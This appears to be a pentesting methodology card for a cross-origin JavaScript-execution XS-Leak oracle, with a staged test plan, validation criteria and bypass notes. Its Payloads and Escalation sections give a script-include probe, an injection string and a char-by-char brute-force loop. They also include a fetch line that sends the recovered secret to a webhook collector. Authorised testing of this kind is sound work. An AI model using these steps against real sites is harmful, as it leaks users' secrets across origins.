# JavaScript Execution XS-Leak Oracle

`pentesting-web/xs-search/javascript-execution-xs-leak.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/xs-search/javascript-execution-xs-leak.md)

> Cross-origin Boolean oracle: include a target endpoint via classic <script src> and detect whether the secret-dependent branch reflects attacker text as executable JS that fires a callback, leaking data char-by-char.

## Fire when you see (fingerprints)
- Authenticated cross-origin target whose response differs by a secret-dependent branch
- Search/debug endpoints accepting callback / cb / jsonp / hint / msg params or a reflected prefix/suffix
- One branch returns attacker-controlled text that parses as valid JavaScript; other branch does not
- JSONP-style endpoints
- Endpoint includable as a classic (no-cors) script


## Test Plan
> Senior-tester execution order for this class. Each case — *trigger* (precondition/observable to confirm first) · *do* (exact action/payload) · *expect* (the signal that means susceptible) · *→* pass/fail routing · floor note where a rung is dangerous. This plan is the executable overlay; the Detection/Exploitation/Payloads sections below are its reference. The card feeds hypotheses — prove on-target and pass the 8-gate before it is a finding.

**P0 · Precondition & trigger-confirm**
- [P0.1] *trigger:* authenticated target user area in scope; two controlled accounts — attacker A (serves PoC page from own origin + webhook.site) and victim B (logged into target). Proxy on. *floor:* the secret you brute-force must be B's own data (controlled-accounts-only); no third-party PII.
- [P0.2] *trigger:* ≥1 cross-origin GET whose body forks on a secret-dependent branch AND is includable as a classic no-cors `<script src>`. *→* none → class N/A, stop.

**P1 · Surface mapping**
- [P1.1] *do:* enumerate authed GET endpoints reflecting a request param into the body — search `?query=`/`?q=`, debug/error-echo, JSONP-style `callback`/`cb`/`jsonp`/`hint`/`msg`. *expect:* param→reflection-context map (string-literal / fn-arg / raw JS / HTML).
- [P1.2] *do:* capture each candidate's `Content-Type`, `X-Content-Type-Options`, CSP. *expect:* flag which return a JS MIME (application/javascript, text/javascript) vs text/html|plain|JSON — this decides executability under nosniff (Notes).
- [P1.3] *do:* find the secret-dependent fork — body differs on B's private state (logged-in vs out, owns-order vs not, token present vs not). *expect:* a 1-bit oracle candidate tied to B's data.

**P2 · Detection probes**
- [P2.1] *do:* from A's origin include candidate as `<script src=...>` (NO crossorigin → no-cors), cache-buster `?r=${crypto.randomUUID()}`, bind onload/onerror. *expect:* onload, parsed without throw. *→* pass: P2.2 · fail (onerror/opaque): next candidate.
- [P2.2] *do:* set callback/hint param to `foo()` so the negative branch reflects attacker text into a JS-parsed position; define global `foo()`/`miss()`. *expect:* callback fires on exactly one branch. *→* pass: P3 · fail: P2.3.
- [P2.3] *do:* for partial reflection, shape with the syntax-preserving close-string/inject-callback/comment pattern (card Payloads — `showResult("");window.parent.foo();//`). *expect:* callback executes on negative branch. *→* pass: P3 · fail: P2.4.
- [P2.4] *do:* re-inspect headers for `nosniff`+non-JS MIME, or CSP `script-src 'none'`. *expect:* either present = execution blocked. *→* nosniff/MIME block: pivot signal to CORB-empty-script / onload-vs-onerror (Bypasses) · CSP kills branch: class N/A here, note & stop.

**P3 · Confirmation**
- [P3.1] *do:* build the probe(url) Promise harness (card Minimal Probe); run both known states (B-secret = X vs ≠ X) back-to-back, fresh script + cache-bust, ≥5 reps. *expect:* positive→no callback (hit=true), negative→callback (hit=false), stable. *→* one stable bit = confirmed oracle.

**P4 · Exploitation ladder**
- [P4.1] *do:* parameterize the guessed char over charset `_0123456789a–z}A–Z` (card Payloads). *expect:* one request = one char/bit.
- [P4.2] *do:* fresh-script/iframe-per-candidate loop walking the charset for the first unknown char of B's OWN secret. *expect:* recover 1 char end-to-end. *floor:* own-account B only; throttle, no high-rate loop (no DoS).
- [P4.3] *do:* chain positions to recover the full controlled-account secret char-by-char, no timing. *expect:* full token/value reconstructed.

**P5 · Escalation & chaining**
- [P5.1] *do:* exfil recovered value to webhook `fetch("https://webhook.site/<id>?flag="+flag)` (card Payloads). *expect:* value lands in webhook log from B-context. *→* set honest severity = what the leaked secret authorizes, not "XS-Leak" generically.
- [P5.2] *do:* if the leaked value is a CSRF token / account selector, chain one concrete cross-origin action against your own B. *expect:* state change proves raised ceiling. *floor:* one action, own account only.

**P6 · Validation (8-gate) & evidence**
- [P6.1] 8-gate: reproducible PoC page · in-scope origin · demonstrated char-recovery (not theoretical) · realistic precondition (B merely visits A's page while logged in — note any required interaction) · controlled-accounts-only · honest severity = demonstrated ceiling. Evidence: self-contained PoC HTML, proxy log of probe requests, webhook hit showing exfil value, screen capture of recovery, header captures proving MIME/nosniff/CSP state.

**P7 · Write-back**
- confirmed / refuted / blocked-by-control (e.g. nosniff+non-JS MIME on every branch, or CSP `script-src 'none'`) + evidence ref → card `## Live results` + project memory.


## Validator

> Discovery ≠ validation (`methodology/VALIDATORS.md`). The finder proposes; a clean-context validator observes this oracle on a replay. The finder never sets `confirmed` or severity.

- **Oracle (signal = real):** a clean-context validator (headless browser) runs the `probe(url)` harness against BOTH known states of the operator's OWN account B (secret = X vs ≠ X), with a fresh `<script>` element + `?r=${crypto.randomUUID()}` cache-bust per probe, ≥5 reps: the benign attacker callback (`window.parent.foo()` / `miss()`) EXECUTES on exactly one secret-dependent branch and not the other, STABLY — a 1-bit execution oracle (not a timing measurement, and not the payload merely appearing in the body). One stable bit distinguishing a known own-account state = confirmed; char-by-char recovery of B's own value end-to-end = the leak demonstrated.
- **Success shapes:** classic no-cors `<script src>` (NEVER `type=module` — modules require CORS and void the oracle); callback-fired-vs-not when the negative branch is fully attacker-controlled JS (`callback`/`cb`/`jsonp`/`hint`/`msg` param, or a JSONP sink); syntax-preserving partial reflection (`showResult("");window.parent.foo();//`) when the branch is only partly controlled; and — under CORB turning the protected response into an empty valid script — the **onload-vs-onerror** signal (callback-vs-no-callback alone is then insufficient). `X-Content-Type-Options: nosniff` + a non-JS MIME on EVERY branch, or `script-src 'none'` on the target response, block execution = blocked-by-control, not refuted.
- **Benign proof (floor):** the brute-forced secret is B's OWN data (controlled-accounts-only, no third-party PII); recover one char end-to-end, then the full own-account value; throttle — one bit per request, no high-rate loop (no DoS). Exfil only to the operator's own `webhook.site` collector from B-context.
- **Severity:** set by the oracle from demonstrated reach via `methodology/SEVERITY-RUBRIC.md` (precondition recorded separately from impact). Anchor: the honest ceiling is **what the leaked secret authorizes**, not "XS-Leak" generically — a cross-origin leak of a CSRF token / account selector that then lands a state-changing action is High; a 1-bit leak of a non-sensitive own-account state is Medium. Precondition = an authenticated victim visits the attacker page (victim-interaction), recorded separately, never folded into the band.
- **Fallback:** clean deterministic oracle (benign callback executes on exactly one branch, ≥5 stable reps; onload-vs-onerror under CORB).

**Dedup:** per-input · key = each secret-dependent, classic-script-includable endpoint (host + route-template + the reflected callback/prefix param and the secret-bearing branch) — each needs its own fix (nosniff+non-JS MIME / CSP / stop reflecting) (`methodology/FINDING-LIFECYCLE.md §4`)


## Detection
- Load target as <script src> and observe whether an attacker callback like window.parent.foo() fires
- Use fresh script element per probe; onload vs onerror plus callback-fired as the signal
- Add cache-buster ?r=${crypto.randomUUID()} for reliability
- Inspect target response headers (MIME, nosniff, CSP) before discarding an endpoint
- One bit per request, simple callback side effect


## Exploitation
- Negative state: attacker text reflected into a JS-parsed context so window.parent.foo() executes; positive state: no callback
- probe(url) returns Promise resolving hit flag; miss() callback sets hit=false
- Iframe-per-candidate brute force walking a flag charset, exfil via fetch to webhook on success
- Syntax-preserving prefix/suffix: close string/arg, inject callback, comment trailing bytes


## Escalation
- Brute-force a secret/flag character-by-character cross-origin without timing measurement
- Exfiltrate recovered secret to attacker webhook


## Bypasses
- Use classic <script src> without crossorigin (no-cors fetch) - do NOT use type=module (modules require CORS)
- CORB may turn a protected response into an empty valid script: switch signal to callback-vs-no-callback / onload-vs-onerror
- Mix execution oracle with script load events (onload/onerror) when endpoint is unstable across browsers


## Payloads
```
<script src="https://target/search?query=${guess}&hint=foo()"></script>
showResult("");window.parent.foo();//");
fetch("https://webhook.site/<id>?flag=" + flag)
flagChars = "_0123456789abcdefghijklmnopqrstuvwxyz}ABCDEFGHIJKLMNOPQRSTUVWXYZ"
```


## Tools
- webhook.site (OOB)
- browser (classic script inclusion)


## Notes
- This is an execution oracle, not a timing oracle
- X-Content-Type-Options: nosniff blocks execution unless MIME is a JS MIME (application/javascript, text/javascript) - text/plain/html/JSON branch gets blocked
- Strict CSP (script-src 'none') on the target response can kill the attacker-controlled branch
- Strongest when the negative branch is fully attacker-controlled JS; partial reflection becomes a payload-shaping problem


## Related
- xs-search/README.md
- cookie-bomb-+-onerror-xs-leak.md
- performance.now-example.md
